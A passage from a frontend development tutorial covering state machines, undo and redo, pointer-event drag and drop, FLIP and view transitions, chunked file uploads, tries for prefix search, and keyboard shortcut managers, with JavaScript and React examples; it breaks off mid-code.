- **Session replay everywhere.** Recording users' screens is powerful and privacy-sensitive. Enable it for a sample, with masking of inputs, and only where users have agreed.
- **Logging every interaction "just in case".** It costs bandwidth and users' battery, and no one reads it. Collect what answers a question you actually have.
- **A homegrown reporter in production** once you have real traffic. The minimal one above teaches the concepts; a maintained service handles source maps, grouping, alerting and privacy controls.

### Practice

1. Add the minimal reporter to a small app, throw errors from a click handler, a promise and a `setTimeout`, and check that all three arrive with breadcrumbs.
2. Build your app with hidden source maps, trigger an error in the production build, and de-minify the stack trace yourself with the `source-map` npm package.
3. Add a custom "search results visible" timing, send it with `sendBeacon`, and compute p50, p75 and p95 from a day of (simulated) data.

Stuck? See the [hints and solutions for this topic](#s31-observability-error-tracking-rum-and-source-maps).

---

# Tier 3: Advanced

---

## 32. State machines

### The problem

A component tracks its state with booleans: `isLoading`, `isError`, `isSuccess`, `isEditing`. Four booleans allow **16 combinations**, but most are impossible: loading *and* error at the same time? Bugs live in those impossible states, plus in transitions that shouldn't happen (clicking "Submit" again while already submitting).

### How it works

A **finite state machine** says:
- The component is in **exactly one state** at a time (`idle`, `loading`, `success`, `error`).
- Only **specific events** are allowed in each state.
- Each allowed event leads to **exactly one next state**.

```text
          FETCH               RESOLVE
  idle ─────────► loading ───────────► success
                    │  ▲                  │
             REJECT │  │ RETRY            │ FETCH
                    ▼  │                  │
                   error ◄────────────────┘ (via loading)
```

### Build it

```js
const fetchMachine = {
  initial: 'idle',
  states: {
    idle:    { on: { FETCH: 'loading' } },
    loading: { on: { RESOLVE: 'success', REJECT: 'error' } },   // FETCH ignored: no double submit
    success: { on: { FETCH: 'loading' } },
    error:   { on: { RETRY: 'loading' } },
  },
};

function transition(machine, state, event) {
  return machine.states[state].on[event] ?? state;   // unknown event → stay put
}

let state = fetchMachine.initial;
state = transition(fetchMachine, state, 'FETCH');    // → 'loading'
state = transition(fetchMachine, state, 'FETCH');    // → 'loading' (ignored: already loading)
state = transition(fetchMachine, state, 'REJECT');   // → 'error'
```

### React version: a reducer with a discriminated union

TypeScript makes impossible states **impossible to write**. Each state carries only the data that makes sense in it:

```tsx
import { useReducer } from 'react';

type State =
  | { status: 'idle' }
  | { status: 'loading' }
  | { status: 'success'; data: string[] }
  | { status: 'error'; message: string };

type Event =
  | { type: 'FETCH' }
  | { type: 'RESOLVE'; data: string[] }
  | { type: 'REJECT'; message: string };

function reducer(state: State, event: Event): State {
  switch (state.status) {
    case 'idle':
    case 'success':
    case 'error':
      return event.type === 'FETCH' ? { status: 'loading' } : state;
    case 'loading':
      if (event.type === 'RESOLVE') return { status: 'success', data: event.data };
      if (event.type === 'REJECT') return { status: 'error', message: event.message };
      return state;   // FETCH while loading: ignored
  }
}

function Results() {
  const [state, dispatch] = useReducer(reducer, { status: 'idle' });
  // state.data only exists when status === 'success', and TypeScript enforces that
  if (state.status === 'success') return <ul>{state.data.map(d => <li key={d}>{d}</li>)}</ul>;
  return <button onClick={() => dispatch({ type: 'FETCH' })}>Load</button>;
}
```

For complex flows (multi-step checkout, file uploads with pause and resume, media players), **XState** adds nested states, parallel states, delayed transitions and a visual editor.

### Pitfalls

- **Overusing it.** A simple toggle doesn't need a state machine. Reach for one when you notice boolean combinations or "this shouldn't be possible" bugs.
- **Data that doesn't belong to the state.** Keep form field values in normal state; the machine models *modes* and *flow*.

### When not to use it

- **A single boolean that really is independent**, such as "is the sidebar open". Two states and one event don't need a machine.
- **A full statechart library for a three-state fetch.** A discriminated union and a reducer give you 90% of the safety with no dependency; reach for XState when you have nested or parallel states, timers and many events.

### Practice

1. Rewrite a component with `isLoading`/`isError`/`data` into the discriminated-union reducer above.
2. Model a file upload as a machine: `idle → uploading ⇄ paused → success | error`, with cancel from any active state.
3. Draw the state diagram *before* coding your next complex component.

Stuck? See the [hints and solutions for this topic](#s32-state-machines).

---

## 33. Undo and redo

### The problem

Text editors, drawing tools, form builders, spreadsheets, kanban boards: users expect Ctrl+Z. Undo is also a safer alternative to "Are you sure?" dialogs: let people delete instantly and offer "Undo" for a few seconds.

### How it works: three stacks

```text
past:    [state1, state2]    ← states you can go back to
present: state3              ← what's on screen
future:  [state4]            ← states you undid (cleared by any new change)
```

- **New change:** push `present` onto `past`, set the new present, **clear `future`**.
- **Undo:** push `present` onto `future`, pop `past` into `present`.
- **Redo:** push `present` onto `past`, pop `future` into `present`.

### Build it

```js
function createHistory(initial, { limit = 100 } = {}) {
  let past = [];
  let present = initial;
  let future = [];

  return {
    get state() { return present; },
    get canUndo() { return past.length > 0; },
    get canRedo() { return future.length > 0; },

    set(next) {
      past = [...past, present].slice(-limit);   // cap memory use
      present = next;
      future = [];                               // a new change invalidates redo
    },
    undo() {
      if (!past.length) return;
      future = [present, ...future];
      present = past[past.length - 1];
      past = past.slice(0, -1);
    },
    redo() {
      if (!future.length) return;
      past = [...past, present];
      present = future[0];
      future = future.slice(1);
    },
  };
}

const history = createHistory({ text: '' });
history.set({ text: 'Hello' });
history.set({ text: 'Hello world' });
history.undo();   // state → { text: 'Hello' }
history.redo();   // state → { text: 'Hello world' }
```

This works because the states are **immutable**: each `set` receives a new object, and old snapshots never change. That's why immutability matters (see the values-vs-references section of [04-javascript-modern-syntax.md](./04-javascript-modern-syntax.md)): with structural sharing, unchanged parts of the state are reused between snapshots, so they're cheap.

### How it works: snapshots vs commands

| Approach | Stores | Pros | Cons |
|---|---|---|---|
| **Snapshots** (above) | Whole states | Simple, always correct | Memory heavy for big documents |
| **Command pattern** | Operations with `do()` and `undo()` | Memory-efficient, enables collaboration | Every operation needs a correct inverse |

```js
// Command pattern: each action knows how to reverse itself
const addItem = (list, item) => ({
  do: () => list.push(item),
  undo: () => list.splice(list.indexOf(item), 1),
});
```

### Pitfalls

- **Recording every keystroke** as an undo step. Group rapid changes (debounce the history push, [topic 1](#1-debounce)) so one Ctrl+Z undoes a word or a pause, not one letter.
- **Mutating state** makes old snapshots change too, which corrupts history.
- **Undoing actions the server already processed.** Undo for server data means sending a compensating request (e.g. restoring a deleted item).

### When not to use it

- **As a replacement for confirmation on irreversible external actions** (sending an email, charging a card). Once it has left the building, "undo" is a new action, not an undo; delay the real action instead ("Sending… Undo" for 5 seconds), as many email clients do.
- **Global undo across unrelated parts of an app.** Users expect Ctrl+Z to undo the last change *in the thing they're editing*. Keep one history per document or editor.
- **Native text inputs.** `<input>` and `<textarea>` already have their own undo stack; don't fight it unless you build a rich editor.

### Practice

1. Build a drawing canvas or todo list with Undo and Redo buttons plus Ctrl+Z and Ctrl+Shift+Z.
2. Group typing into one undo step per pause.
3. Build "Deleted, Undo" toasts that delay the real delete request for 5 seconds.

Stuck? See the [hints and solutions for this topic](#s33-undo-and-redo).

---

## 34. Drag and drop with pointer events

### The problem

Kanban boards, sortable lists, sliders, resizable panels, file drop zones. The native HTML Drag and Drop API (`draggable="true"`) is fine for dropping files from the desktop, but it doesn't work on most touch screens and is hard to style. For in-page dragging, use **pointer events**.

### How it works

**Pointer events** unify mouse, touch and pen into one API (`pointerdown`, `pointermove`, `pointerup`). The key trick is **`setPointerCapture`**: after `pointerdown`, every following pointer event goes to your element even if the pointer moves outside it, so the drag doesn't "drop" when the user moves fast.

### Build it

```html
<div id="card" style="width:120px; padding:16px; background:#dbeafe; touch-action:none; cursor:grab">Drag me</div>
<script>
const card = document.getElementById('card');
let startX = 0, startY = 0, offsetX = 0, offsetY = 0;

card.addEventListener('pointerdown', (e) => {
  card.setPointerCapture(e.pointerId);              // keep receiving events during the drag
  startX = e.clientX - offsetX;
  startY = e.clientY - offsetY;
  card.style.cursor = 'grabbing';
});

card.addEventListener('pointermove', (e) => {
  if (!card.hasPointerCapture(e.pointerId)) return; // not dragging
  offsetX = e.clientX - startX;
  offsetY = e.clientY - startY;
  card.style.transform = `translate(${offsetX}px, ${offsetY}px)`;   // compositor-only (topic 19)
});

function endDrag() { card.style.cursor = 'grab'; }    // capture is released automatically on pointerup
card.addEventListener('pointerup', endDrag);
card.addEventListener('pointercancel', endDrag);   // the system interrupted the gesture (scroll takeover, call)
</script>
```

`touch-action: none` stops the browser from scrolling or zooming the page when the user drags on touch screens.

### Build it: sortable lists need extra steps

1. On drag start, record the item and its index.
2. On move, find which item is under the pointer (compare the pointer's Y with each item's `getBoundingClientRect()` midpoint, measured **once** at drag start to avoid layout thrashing).
3. Show a placeholder at the target position.
4. On drop, update the **data** (reorder the array), not just the DOM, and let rendering follow.

Libraries such as **dnd-kit** (React) handle these details along with auto-scrolling, collision detection and accessibility.

### Accessibility

Dragging is impossible for keyboard and many assistive technology users. Always provide an alternative: "Move up" and "Move down" buttons, or a keyboard mode (Space to pick up, arrow keys to move, Space to drop), with live-region announcements ("Item 3 moved to position 1").

### Pitfalls

- **Forgetting `touch-action: none`** means the page scrolls instead of dragging on phones.
- **Animating `top`/`left`** instead of `transform` makes dragging janky.
- **Updating data on every move** re-renders constantly. Show movement visually during the drag; commit the data once on drop.
- **Not handling `pointercancel`**, which fires when the system interrupts the gesture (a phone call, the browser taking over a scroll). The example handles it; without it, a card can be left half-dragged.
- **Losing the drag on fast movement** because listeners are on the element and the pointer leaves it. `setPointerCapture` fixes this; the older fix was listening on `document`.

### When not to use it

- **Files dragged from the desktop**: that needs the native Drag and Drop API (`dragover`, `drop`, `event.dataTransfer.files`); pointer events can't receive files.
- **Drag as the only way** to do something. Always offer buttons or keyboard alternatives.
- **Hand-rolled sortable lists in production** when dnd-kit (or a similar library) gives you auto-scroll, collision detection, touch sensors and accessible announcements.

For animating items smoothly into their new positions after a drop, see FLIP in [topic 35](#35-animating-layout-changes-flip-and-the-view-transitions-api).

### Practice

1. Build the draggable card, then constrain it inside a parent box.
2. Build a sortable list with keyboard "Move up/down" support.
3. Build a two-column kanban board where cards move between columns.

Stuck? See the [hints and solutions for this topic](#s34-drag-and-drop-with-pointer-events).

---

## 35. Animating layout changes: FLIP and the View Transitions API

### The problem

When a list is re-sorted, an item is removed, a card expands into a detail view or a grid changes from 3 to 4 columns, elements **jump** to their new positions. Users lose track of what moved where. Good motion explains change: the item visibly slides to its new place.

But the obvious way to animate layout (transition `top`, `left`, `width`, `height`) triggers layout on every frame and stutters ([topic 19](#19-css-performance)). And CSS can't transition between two *layouts* at all: a `display: grid` that gains a column has no "in between" for the browser to animate.

### How it works

Two techniques solve this, one old and one new:

**FLIP** (First, Last, Invert, Play) is a JavaScript technique that turns any layout change into a cheap `transform` animation:

1. **First**: measure where each element is now (`getBoundingClientRect()`).
2. **Last**: make the DOM change (re-order, add a class), then measure the new positions.
3. **Invert**: apply a `transform` that moves each element *back* to where it was, so visually nothing has changed yet.
4. **Play**: remove the transform with a transition, and the element glides from the old position to the new one. Only `transform` animates, so it runs on the compositor.

The trick is that steps 2 and 3 happen in the same frame, before the browser paints, so the user never sees the jump.

**The View Transitions API** does something similar inside the browser: it takes a **screenshot** of the old state, lets you update the DOM, takes a snapshot of the new state, and cross-fades or morphs between them with CSS animations you can customize. Same-document view transitions (`document.startViewTransition()`) are Baseline since October 2025, and cross-document transitions between pages of a multi-page site (the `@view-transition` CSS rule) work in Chrome 126+, Safari 18.2+ and, since December 2026, Firefox 162+. That last arrival is brand new, so many Firefox users are still on older versions; this is fine, because a browser that doesn't know `@view-transition` just navigates without the animation.

| | FLIP | View Transitions |
|---|---|---|
| Works by | Measuring elements and animating `transform` | Snapshotting old and new states as images |
| Best for | Reordering lists, moving items, fine control | Route changes, element morphs between views, theme switches |
| Interactivity during animation | Elements stay live | The page shows snapshots; input is blocked until the transition finishes |
| Code | More JavaScript | A function call plus CSS |
| Support | Everywhere | Baseline (same-document); feature-detect and skip the animation elsewhere |

### Build it: FLIP for a re-sortable list

```js
function flip(container, mutate, { duration = 300 } = {}) {
  const items = [...container.children];
  const first = new Map(items.map(el => [el, el.getBoundingClientRect()]));   // F

  mutate();                                                                    // the DOM change

  for (const el of container.children) {
    const before = first.get(el);
    if (!before) continue;                                    // new element: let it fade in some other way
    const after = el.getBoundingClientRect();                 // L
    const dx = before.left - after.left;
    const dy = before.top - after.top;
    if (!dx && !dy) continue;
    el.animate(                                               // I + P, with the Web Animations API
      [{ transform: `translate(${dx}px, ${dy}px)` }, { transform: 'translate(0, 0)' }],
      { duration, easing: 'cubic-bezier(0.2, 0, 0, 1)' },
    );
  }
}

// usage: shuffle a list with motion
sortButton.addEventListener('click', () => {
  flip(list, () => {
    const sorted = [...list.children].sort((a, b) => a.textContent.localeCompare(b.textContent));
    list.append(...sorted);                                   // moving nodes re-orders them
  });
});
```

`element.animate()` (the Web Animations API) is the cleanest way to Play: it animates from the inverted position to the natural one and cleans up after itself, with no classes or `transitionend` listeners. Note that FLIP reads layout for every element twice; do all reads together, as here, to avoid thrashing ([topic 16](#16-the-rendering-pipeline-and-layout-thrashing)).

### Build it: View Transitions

```js
function updateWithTransition(update) {
  if (!document.startViewTransition || matchMedia('(prefers-reduced-motion: reduce)').matches) {
    update();                                   // no support or user prefers less motion: just update
    return;
  }
  document.startViewTransition(() => update());
}

// e.g. switching a gallery from grid to list layout
toggle.addEventListener('click', () =>
  updateWithTransition(() => gallery.classList.toggle('list-view')));
```

By default the whole page cross-fades. To make a specific element **morph** between its old and new positions and sizes, give it a unique `view-transition-name` in both states:

```css
.product-card.selected .thumbnail,
.product-detail .hero-image {
  view-transition-name: product-hero;          /* same name in old and new state = morph */
}

::view-transition-old(root),
::view-transition-new(root) {
  animation-duration: 200ms;                   /* customize the default cross-fade */
}
```

`startViewTransition()` returns a `ViewTransition` object with three promises: `updateCallbackDone` (your DOM update finished), `ready` (the animation is about to start) and `finished` (the transition is complete). Use `ready` to run custom animations with `element.animate()` on the `::view-transition-*` pseudo-elements.

### React version

React 19.3 has a `<ViewTransition>` component that runs browser view transitions for updates made inside `startTransition`, `useDeferredValue` or Suspense reveals; see [06-react-guide.md §4.11](./06-react-guide.md#411-newest-additions-react-191-192-and-193). For list reordering with FLIP in React, measure in `useLayoutEffect` (which runs after the DOM update but before paint, exactly the FLIP window):

```tsx
import { useLayoutEffect, useRef } from 'react';

export function useFlip<T extends HTMLElement>(deps: unknown[]) {
  const containerRef = useRef<T>(null);
  const positions = useRef(new Map<string, DOMRect>());

  useLayoutEffect(() => {
    const container = containerRef.current;
    if (!container) return;
    const children = [...container.children] as HTMLElement[];
    for (const el of children) {
      const key = el.dataset.flipKey;
      if (!key) continue;
      const before = positions.current.get(key);
      const after = el.getBoundingClientRect();
      if (before) {
        const dx = before.left - after.left, dy = before.top - after.top;
        if (dx || dy) {
          el.animate([{ transform: `translate(${dx}px, ${dy}px)` }, { transform: 'none' }],
                     { duration: 300, easing: 'ease-out' });
        }
      }
      positions.current.set(key, after);          // remember for the next change
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, deps);

  return containerRef;
}

function SortableList({ items }: { items: { id: string; label: string }[] }) {
  const ref = useFlip<HTMLUListElement>([items]);
  return <ul ref={ref}>{items.map(i => <li key={i.id} data-flip-key={i.id}>{i.label}</li>)}</ul>;
}
```

The positions recorded after one change become the "First" of the next change, which is why it works without measuring before React updates. Libraries such as Motion (`layout` prop) and dnd-kit use this same idea.

### Pitfalls

- **Ignoring `prefers-reduced-motion`.** Large movement can make some users dizzy or nauseous. Skip or shorten animations when the user asks for less motion.
- **Duplicate `view-transition-name`s.** Each name must be unique on the page at the moment of the snapshot, or the transition is skipped.
- **Long view transitions block interaction.** While a transition runs, the user sees snapshots. Keep them short (150–300 ms).
- **FLIP on hundreds of elements.** Measuring and animating 1,000 items costs more than it gives. Animate only items in or near the viewport.
- **Interrupted animations.** A second change during a FLIP animation measures elements mid-flight. Cancel running animations first (`el.getAnimations().forEach(a => a.cancel())`) or measure including the current transform.
- **Using `scale` FLIP on elements with text** distorts it during the animation. For size changes, animate a wrapper or use view transitions.

### When not to use it

- **Motion with no meaning.** Animate to explain a change (where did this item go?), not to decorate.
- **Very frequent updates**, such as a live leaderboard that changes every 200 ms. Constant motion is distracting; update in place.
- **When it delays the user.** A 600 ms page transition on every navigation makes a fast app feel slow.

### Practice

1. Build a list that can be sorted by name or price with FLIP animations. Add and remove items, too: fade new items in and old ones out.
2. Add a view transition to a gallery that switches between grid and list layouts, with the selected image morphing using `view-transition-name`.
3. Make both respect `prefers-reduced-motion`, and test by toggling the setting in DevTools → Rendering → "Emulate CSS media feature prefers-reduced-motion".

Stuck? See the [hints and solutions for this topic](#s35-animating-layout-changes-flip-and-the-view-transitions-api).

---

## 36. File uploads: progress and chunking

### The problem

Users upload large photos, videos and documents. They need **progress**, the ability to **cancel**, and large uploads shouldn't restart from zero when the connection drops at 95%.

### How it works

An upload is a long-running request whose body is a file. Three things make it production-grade: **validate early** (before wasting minutes of bandwidth), **report progress and allow cancel** (the user must see that something is happening and be able to stop it), and for large files **split into chunks** that can be retried and resumed individually. The server stitches the chunks back together.

### Build it: progress with `XMLHttpRequest`

`fetch` has no upload progress events. The only workaround is streaming the request body through a `ReadableStream` and counting bytes as they pass. That needs `duplex: 'half'`, works only over HTTP/2 or HTTP/3, and for years worked only in Chromium browsers (Chrome 105+); Firefox 162 and Safari 27.3 added streaming request bodies only in December 2026, so most of their users don't have it yet. It also counts bytes handed to the network stack, not bytes the server received. So for progress bars, the older `XMLHttpRequest` is still the standard tool:

```js
function uploadFile(file, url, { onProgress, signal } = {}) {
  return new Promise((resolve, reject) => {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', url);

    xhr.upload.onprogress = (e) => {
      if (e.lengthComputable) onProgress?.(e.loaded / e.total);
    };
    xhr.onload = () => (xhr.status >= 200 && xhr.status < 300)
      ? resolve(xhr.response)
      : reject(new Error(`HTTP ${xhr.status}`));
    xhr.onerror = () => reject(new Error('Network error'));
    xhr.onabort = () => reject(new DOMException('Upload canceled', 'AbortError'));
    if (signal?.aborted) return reject(signal.reason);           // canceled before it started
    signal?.addEventListener('abort', () => xhr.abort(), { once: true });

    const form = new FormData();
    form.append('file', file);
    xhr.send(form);
  });
}

// usage
let controller = null;
input.addEventListener('change', async () => {
  const file = input.files[0];
  if (!file) return;
  controller = new AbortController();           // a NEW controller per upload: an aborted one stays aborted forever
  try {
    await uploadFile(file, '/api/upload', {
      onProgress: p => { progressBar.value = p * 100; },
      signal: controller.signal,
    });
    showStatus('Upload complete.');
  } catch (err) {
    showStatus(err.name === 'AbortError' ? 'Upload canceled.' : 'Upload failed. Please try again.');
  }
});
cancelButton.addEventListener('click', () => controller?.abort());
```

Two details in the usage matter. An `AbortController` is single-use: once aborted it stays aborted, so one shared controller would make every upload after the first cancel impossible to start or to cancel. And the `await` sits in a `try/catch`, because a canceled or failed upload rejects, and an unhandled rejection in an event handler tells the user nothing.

### Build it: validate before uploading

```js
const MAX_BYTES = 10 * 1024 * 1024;   // 10 MB
const ALLOWED = ['image/jpeg', 'image/png', 'image/webp'];

function validate(file) {
  if (!ALLOWED.includes(file.type)) return 'Only JPEG, PNG or WebP images are allowed.';
  if (file.size > MAX_BYTES) return 'File must be smaller than 10 MB.';
  return null;
}
```

Client-side checks are for **user experience only**. A user can bypass them, so the server must validate again.

Show image previews instantly, without uploading, using `URL.createObjectURL(file)` (and call `URL.revokeObjectURL` when done to free memory).

### Build it: chunked and resumable uploads

For big files, split the file with `Blob.slice()` and upload pieces:

```js
async function uploadInChunks(file, uploadId, chunkSize = 5 * 1024 * 1024) {
  const total = Math.ceil(file.size / chunkSize);
  for (let index = 0; index < total; index++) {
    const chunk = file.slice(index * chunkSize, (index + 1) * chunkSize);
    await retry(() => fetch(`/api/uploads/${uploadId}/chunks/${index}`, {   // retry from topic 6
      method: 'PUT',
      body: chunk,
    }).then(res => { if (!res.ok) throw new Error(`HTTP ${res.status}`); }));
  }
  await fetch(`/api/uploads/${uploadId}/complete`, { method: 'POST' });
}
```

If the connection drops, ask the server which chunks it already has and continue from there. Chunks can also be uploaded in parallel with the promise pool from [topic 7](#7-limiting-concurrency-promise-pool). Cloud storage services offer this natively (e.g. S3 multipart uploads), and the **tus** protocol standardizes resumable uploads.

### Pitfalls

- **Trusting `file.type`.** It comes from the file extension and is easy to fake. Real validation happens on the server.
- **Reading whole huge files into memory** (`FileReader.readAsDataURL` on a 2 GB video). Use `slice()` and streams.
- **No cancel button** for large uploads.
- **Losing the upload on page navigation.** Warn with a `beforeunload` handler while an upload is in progress.

### When not to use it

- **Chunking small files.** Below a few MB, one request with progress is simpler and faster.
- **Building your own resumable protocol** when your storage provider already has one (S3 multipart uploads with presigned URLs, tus, Google Cloud resumable uploads). Upload directly from the browser to storage with short-lived signed URLs instead of streaming files through your own servers.

### Practice

1. Build an image uploader with drag-and-drop from the desktop, previews, validation, a progress bar and cancel.
2. Upload several files in parallel with a concurrency limit of 3.
3. Simulate a dropped connection halfway through a chunked upload, then resume it.

Stuck? See the [hints and solutions for this topic](#s36-file-uploads-progress-and-chunking).

---

## 37. Trie: fast prefix search

### The problem

Autocomplete over 100,000 local items (product names, contacts, commands in a command palette). Filtering the whole array with `startsWith` on every keystroke means 100,000 string comparisons each time.

### How it works

A **trie** (prefix tree) stores words character by character. Words that share a prefix share a path. Finding all words starting with "car" means walking `c → a → r` (3 steps, however many words exist), then collecting everything below that node.

```text
(root)
  └─ c
     └─ a
        ├─ r ✓ (car)
        │  ├─ d ✓ (card)
        │  └─ t ✓ (cart)
        └─ t ✓ (cat)
```

### Build it

```js
class Trie {
  #root = { children: new Map(), word: null };

  insert(word) {
    let node = this.#root;
    for (const ch of word.toLowerCase()) {
      if (!node.children.has(ch)) node.children.set(ch, { children: new Map(), word: null });
      node = node.children.get(ch);
    }
    node.word = word;   // marks the end of a word (keeps the original casing)
  }

  search(prefix, limit = 10) {
    let node = this.#root;
    for (const ch of prefix.toLowerCase()) {
      node = node.children.get(ch);
      if (!node) return [];                   // no word has this prefix
    }
    const results = [];
    const stack = [node];
    while (stack.length && results.length < limit) {
      const current = stack.pop();
      if (current.word !== null) results.push(current.word);
      for (const child of [...current.children.values()].reverse()) stack.push(child);
    }
    return results;
  }
}

const trie = new Trie();
['Car', 'Card', 'Cart', 'Cat', 'Dog'].forEach(w => trie.insert(w));
trie.search('car');   // → ['Car', 'Card', 'Cart']
trie.search('x');     // → []
```

**Cost:** the lookup takes time proportional to the **prefix length** plus the number of results, not the dataset size. The trade-off is memory: one node per character.

### When to use what

| Situation | Approach |
|---|---|
| A few thousand items | `array.filter(s => s.toLowerCase().includes(q))` is fine. Measure first. |
| Large local dataset, prefix matching | Trie |
| Typo tolerance, ranking by relevance | A fuzzy search library (e.g. Fuse.js, MiniSearch) |
| Millions of items, or server data | Server-side search (Elasticsearch, Algolia, a database full-text index) |

### Pitfalls

- **Building the trie on every keystroke.** Build it once when the data loads (possibly in a Web Worker, [topic 18](#18-keeping-the-main-thread-free-chunking-and-web-workers)).
- **Only prefix matching.** Users searching "phone" won't find "iPhone". For "contains" matching, also insert word suffixes or use a search library.
- **Unicode.** Lowercasing and accents (é vs e) need care. `str.normalize('NFD').replace(/\p{Diacritic}/gu, '')` strips accents.

### When not to use it

- **Small lists**: `filter` over a few thousand strings takes well under a millisecond.
- **"Contains" or fuzzy matching**: a trie only does prefixes. Use a search library or a server index.
- **Memory-constrained devices with huge vocabularies**: a trie with millions of nodes can use hundreds of MB. Compressed tries (radix trees), sorted arrays with binary search, or server-side search fit better.

### Practice

1. Insert 100,000 generated words and compare trie search time with `array.filter(startsWith)`.
2. Add ranking: return the most frequently chosen words first.
3. Build a command palette (Ctrl+K) using the trie, with keyboard navigation from [topic 29](#29-accessibility-for-interactive-components).

Stuck? See the [hints and solutions for this topic](#s37-trie-fast-prefix-search).

---

## 38. Keyboard shortcuts and command palettes

### The problem

Power users live on the keyboard: `Ctrl+K` to open a command palette, `/` to focus search, `j`/`k` to move through a list, `Ctrl+Z` to undo ([topic 33](#33-undo-and-redo)). Keyboard shortcuts make expert users dramatically faster, and a command palette makes every feature discoverable.

But naive shortcut handling causes real bugs: typing "j" in a comment box jumps to the next email, `Ctrl+K` conflicts with the browser's own shortcut, shortcuts break on non-US keyboard layouts, the same key does different things in a modal and the page behind it, and screen reader users lose keys they need.

### How it works

A robust shortcut system has four parts:

1. **One listener** on `document` for `keydown`, not one per component.
2. **Normalization**: turn an event into a canonical string such as `"mod+k"` (where `mod` means `Cmd` on macOS and `Ctrl` elsewhere), so bindings are written once.
3. **Context and scopes**: ignore single-key shortcuts while the user is typing in an input, `textarea`, `select` or `contenteditable`; give an open modal priority over the page.
4. **Discoverability**: a help dialog (often opened with `?`) and shortcuts shown next to commands in menus and the palette.

**`key` vs `code`.** `event.key` is the *character* produced (`"k"`, `"K"`, `"й"` on a Russian layout, `"/"`). `event.code` is the *physical key* (`"KeyK"`, `"Slash"`) regardless of layout. Use `key` for letter shortcuts users think of by name ("press K"), and `code` for position-based shortcuts like WASD in games. Note that `/` needs `Shift` on some layouts, so `key === '/'` is more reliable than checking `code`.

### Build it: a small shortcut manager

```js
const isMac = /Mac|iPhone|iPad/.test(navigator.platform || navigator.userAgent);

function normalize(event) {
  const mod = isMac ? event.metaKey : event.ctrlKey;
  const other = isMac ? event.ctrlKey : event.metaKey;   // Ctrl on a Mac; the Windows key elsewhere
  const parts = [];
  if (mod) parts.push('mod');
  if (other) parts.push(isMac ? 'ctrl' : 'meta');        // so Ctrl+K on a Mac is "ctrl+k", never a plain "k"
  if (event.altKey) parts.push('alt');
  const modified = mod || other || event.altKey;
  const single = event.key.length === 1;
  // With a modifier, Shift matters and letter case doesn't: "mod+shift+k".
  // Without one, the typed character already includes Shift ("?" or "K"): keep it as typed.
  if (event.shiftKey && (!single || modified)) parts.push('shift');
  parts.push(single && !modified ? event.key : event.key.toLowerCase());
  return parts.join('+');                     // "mod+k", "?", "K", "shift+enter", "escape"
}

function isTyping(target) {
  return target instanceof HTMLElement &&
    (target.isContentEditable || ['INPUT', 'TEXTAREA', 'SELECT'].includes(target.tagName));
}

function createShortcuts() {
  const scopes = [new Map()];                 // a stack: ONLY the top scope is active (e.g. an open modal)

  document.addEventListener('keydown', (event) => {
    if (event.defaultPrevented || event.isComposing) return;     // IME composition (e.g. Japanese input)
    const combo = normalize(event);
    const binding = scopes.at(-1).get(combo);  // lower scopes are hidden: page shortcuts can't fire behind a modal
    if (!binding) return;
    const hasModifier = /(^|\+)(mod|ctrl|meta|alt)\+/.test(combo);
    if (isTyping(event.target) && !hasModifier && !binding.allowInInputs) return;
    event.preventDefault();
    binding.handler(event);
  });

  return {
    bind(combo, handler, { description = '', allowInInputs = false } = {}) {
      const scope = scopes.at(-1);            // binds into whichever scope is on top right now
      scope.set(combo, { handler, description, allowInInputs });
      return () => scope.delete(combo);
    },
    pushScope() {                             // e.g. when a modal opens; call the returned function when it closes
      const scope = new Map();
      scopes.push(scope);
      return () => {                          // remove THIS scope, even if scopes are closed out of order
        const i = scopes.indexOf(scope);
        if (i > 0) scopes.splice(i, 1);
      };
    },
    list() { return [...scopes.at(-1)].map(([combo, b]) => ({ combo, description: b.description })); },   // what works right now
  };
}

const shortcuts = createShortcuts();
shortcuts.bind('mod+k', () => palette.open(), { description: 'Open command palette', allowInInputs: true });
shortcuts.bind('/', () => searchInput.focus(), { description: 'Focus search' });
shortcuts.bind('?', () => helpDialog.showModal(), { description: 'Show keyboard shortcuts' });
shortcuts.bind('j', () => selectNext(), { description: 'Next item' });
shortcuts.bind('k', () => selectPrevious(), { description: 'Previous item' });
```

Display shortcuts the way the user's platform writes them: `⌘K` on macOS, `Ctrl+K` elsewhere. The `list()` function feeds the help dialog, so documentation can't drift from the real bindings.

**A design decision to notice: scopes are exclusive.** While a modal's scope is on top, nothing bound in the page's scope can fire, even keys the modal never bound. That is the safe default: the alternative ("fall through to the scope below when the top one has no binding") sounds convenient, but it means `j` moves the selection in a list the user can't see behind the dialog. If a shortcut really must work everywhere (say, `mod+k`), bind it again inside the new scope; being explicit costs one line and prevents a whole class of bugs.

### Build it: a command palette

A command palette is an **accessible combobox** ([topic 29](#29-accessibility-for-interactive-components)) over a list of commands, opened by a shortcut, filtered as you type ([topic 37](#37-trie-fast-prefix-search) or a fuzzy matcher for large lists), inside a modal `<dialog>` so focus is trapped and `Escape` closes it:

```js
const commands = [
  { id: 'new-doc', title: 'New document', shortcut: 'mod+n', run: () => createDocument() },
  { id: 'theme', title: 'Toggle dark mode', run: () => toggleTheme() },
  { id: 'settings', title: 'Open settings', run: () => navigate('/settings') },
];

function filterCommands(query) {
  const q = query.trim().toLowerCase();
  if (!q) return commands;
  // Simple ranking: prefix matches first, then word-start matches, then substring matches
  const score = c => {
    const t = c.title.toLowerCase();
    if (t.startsWith(q)) return 0;
    if (t.split(/\s+/).some(w => w.startsWith(q))) return 1;
    return t.includes(q) ? 2 : Infinity;
  };
  return commands.map(c => [score(c), c]).filter(([s]) => s < Infinity)
    .sort((a, b) => a[0] - b[0]).map(([, c]) => c);
}
```

The rendering, keyboard navigation (`ArrowUp`/`ArrowDown`/`Enter`), `aria-activedescendant` and live-region result counts are exactly the capstone's ([topic 43](#43-capstone-an-accessible-fast-autocomplete)); the palette is a great second build of that pattern. Push a shortcut scope when it opens and pop it when it closes, so `j`/`k` don't fire in the page behind it.

### React version

```tsx
import { useEffect, useEffectEvent } from 'react';

type Options = { allowInInputs?: boolean; enabled?: boolean };

export function useShortcut(combo: string, handler: (e: KeyboardEvent) => void, { allowInInputs = false, enabled = true }: Options = {}) {
  // useEffectEvent: always calls the latest handler without re-subscribing on every render
  const onKey = useEffectEvent((event: KeyboardEvent) => {
    if (event.defaultPrevented || event.isComposing) return;
    if (normalize(event) !== combo) return;
    const target = event.target as HTMLElement | null;
    const typing = !!target && (target.isContentEditable || ['INPUT', 'TEXTAREA', 'SELECT'].includes(target.tagName));
    if (typing && !allowInInputs && !combo.includes('mod')) return;
